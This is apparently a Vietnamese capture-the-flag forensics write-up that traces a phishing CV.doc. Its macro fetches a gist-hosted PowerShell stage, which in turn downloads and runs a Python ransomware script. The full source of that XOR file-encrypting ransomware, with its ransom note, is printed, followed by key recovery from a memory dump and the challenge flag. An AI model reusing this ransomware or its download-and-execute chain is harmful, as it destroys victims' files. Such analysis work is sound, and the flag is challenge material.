# WannaGame_Freshman_2026 - Recruitment

## Description

<img width="1057" height="396" alt="image" src="https://github.com/user-attachments/assets/4edb4e3e-476a-497e-97a6-7e34e163cb1c" />

Khi unzip, artifacts bao gồm filesystem của HR và minidump của `python.exe`.

## Phishing data

Tại đường dẫn `\root\Users\Public\Desktop` của HR, xuất hiện 

<img width="983" height="63" alt="image" src="https://github.com/user-attachments/assets/51d38e06-2950-4e5b-a7c9-9f8c1374b4b3" />

Sử dụng online viewer tool `https://www.emlreader.com/` để đọc

<img width="1052" height="921" alt="Screenshot 2026-12-17 174046" src="https://github.com/user-attachments/assets/183a1adf-b951-4cc2-a1fa-9fe49cea6e5f" />

Unzip `CV.zip` với password được cấp, thu được 

<img width="765" height="82" alt="image" src="https://github.com/user-attachments/assets/59d25a12-578b-4d75-be49-8ad1c4fd00b5" />

Dựa vào kịch bản, có thể HR đã click và file này và Enable content, dẫn đến bị dính malware. Từ đó, mình suy ra được `CV.doc` có thể chứa `macros`

Sử dụng tool `olevba` để kiểm tra xem có đoạn script `macros` nào không

<img width="1394" height="1003" alt="image" src="https://github.com/user-attachments/assets/005ce498-318a-4bb4-bd7b-2deba9ae5b73" />

Hàm `AutoOpen` tự thực thi mỗi khi mở `CV.doc` lên, nó thực thi hàm `x`, hàm `x` thực thi lệnh liên quan đến link https://gist.github.com/erin2483921/2236f261401a73a2439f3686e4fb6687/raw

Mở link đó

<img width="1914" height="95" alt="image" src="https://github.com/user-attachments/assets/54c718d3-dbea-4fab-ba5b-aa738a43b36e" />

Tiếp tục thực thi lệnh trên bằng powershell, có thêm flag `-e`, (thông tin tại https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_pwsh?view=powershell-7.6) chứng tỏ đoạn mã thực thi đã bị encode bằng base64, tiến hành decode

<img width="1540" height="747" alt="image" src="https://github.com/user-attachments/assets/58eb0b29-bfe8-4ce1-8421-d0f9cd492c6f" />

Đoạn mã thực thi trên tiếp tục gọi và thực thi tại link https://gist.githubusercontent.com/erin2483921/b088f0ed0f7e366f76565290fb7576de/raw/update.py

Kiêm tra xem link đó có gì, 

```python
import ctypes,os,sys,time
import traceback
KEY32=ctypes.windll.Kernel32
KEY32.VirtualAlloc.restype=ctypes.c_void_p
KEY32.VirtualAlloc.argtypes=[ctypes.c_void_p,ctypes.c_size_t,ctypes.c_ulong,ctypes.c_ulong]
m,r,p=0x1000,0x2000,0x04
s_name="update.py"
KEY_size=32
f_size=60
marker=b'\xAA\xBB\xCC\xDD\xEE\xFF\x11\x22'

def encrypt(d,KEY):
    if not KEY:return b''
    o=bytearray()
    KEYl=len(KEY)
    for i,b in enumerate(d):o.append(b^KEY[i%KEYl])
    return bytes(o)

def note():
    return """
<==================================================================
                    !!! HI !!!
<==================================================================

Your networK has been breached and all your files have been encrypted.
Do not waste your time attempting to recover them. We use a military-
grade encryption algorithm that is impossible to breaK =))

There is no way to restore your file.

Sincerely,
Nobody

<==================================================================
    [System is locKEYed. Awaiting further commands...]
<==================================================================
"""
def run():
    pth = "C:\\Users\\Public\\Importance\\"
    f_list=[f for f in os.listdir("C:\\Users\\Public\\Importance\\") if os.path.isfile(os.path.join("C:\\Users\\Public\\Importance",f)) and f!=s_name and not f.endswith('.enc')]
    if not f_list:return
    e_size=f_size+KEY_size+len(marker)
    t_size=4+(len(f_list)*e_size)
    m_ptr=KEY32.VirtualAlloc(None,t_size,m|r,p)
    if not m_ptr:sys.exit(1)
    c_off=0
    for f_name in f_list:
        try:
            KEY=os.urandom(KEY_size)
            f_bytes=f_name.encode('utf-8')[:f_size].ljust(f_size,b'\x00')
            blob=f_bytes+KEY+marker
            buff=(ctypes.c_char*len(blob)).from_buffer_copy(blob)
            ctypes.memmove(m_ptr+c_off,buff,len(blob))
            c_off+=e_size
            with open(pth + f_name, "rb") as f_in:
                p_text=f_in.read()
            c_text=encrypt(p_text,KEY)
            with open(pth +f_name+".enc","wb") as f_out:
                f_out.write(c_text)
            os.remove(pth +f_name)

        except OSError: traceback.print_exc()
    os.system('cls' if os.name=='nt' else 'clear')
    print(note())
    with open("C:\\Users\\Public\\Importance\\note.txt", "w") as f:
        f.write(note())
    try:
        while True:time.sleep(3600)
    except KEYeyboardInterrupt:sys.exit(0)
if __name__=="__main__":
    run()
```

Script trên có chức năng mã hóa các file trong thư mục của HR. Ta biết được `flag.txt` đã bị mã hóa thành `flag.txt.enc` trong filesystem của HR.

Chú ý hàm encrypt, minh có thể decrypt được nếu có `KEY`, nhưng kiếm giá trị của `KEY` ở đâu? Trong khi trong script `KEY` lại gán bằng `os.urandom()` có độ dài 32 bytes.

Chú ý biến `blob` có giá trị bằng `f_bytes+KEY+marker`, mà `marker` bằng `b'\xAA\xBB\xCC\xDD\xEE\xFF\x11\x22'`.

Trong minidump `python.exe.dump` có thể còn chứa giá trị của `blob` trong `heap`.

Dựa vào marker, ta có thể tìm được `blob`

<img width="1611" height="182" alt="image" src="https://github.com/user-attachments/assets/da6df6cb-55fb-4eff-8b29-8f5ea53fca3b" />

Ta có 7 khả năng là giá trị của `blob`, thử với mỗi khả năng, trích xuất được `KEY` có dạng hex tại 64 ký tự đầu tiên

Sử dụng code sau để thử từng giá trị `KEY` tại mỗi khả năng của giá trị `blob`

```python
# thử KEY tương ứng với mỗi khả năng của giá trị blob
K = bytes.fromhex("c49850c3b68fb25f6b92ad414fa099a4e237ab30bca0d0a61983699710008622")

def decrypt(d, KEY):
    o=bytearray()
    KEYl=len(KEY)
    for i,b in enumerate(d):o.append(b^KEY[i%KEYl])
    return bytes(o)

with open("flag.txt.enc", "rb") as f:
    c_dat = f.read()
    with open("flag.txt", "wb") as g:
        g.write(decrypt(c_dat, K))
```

Thu được flag:

`W1{Th1s_1S_4_R3w4rd_4_rev0v3r1ng!@#$%!%@$%!^!&}`









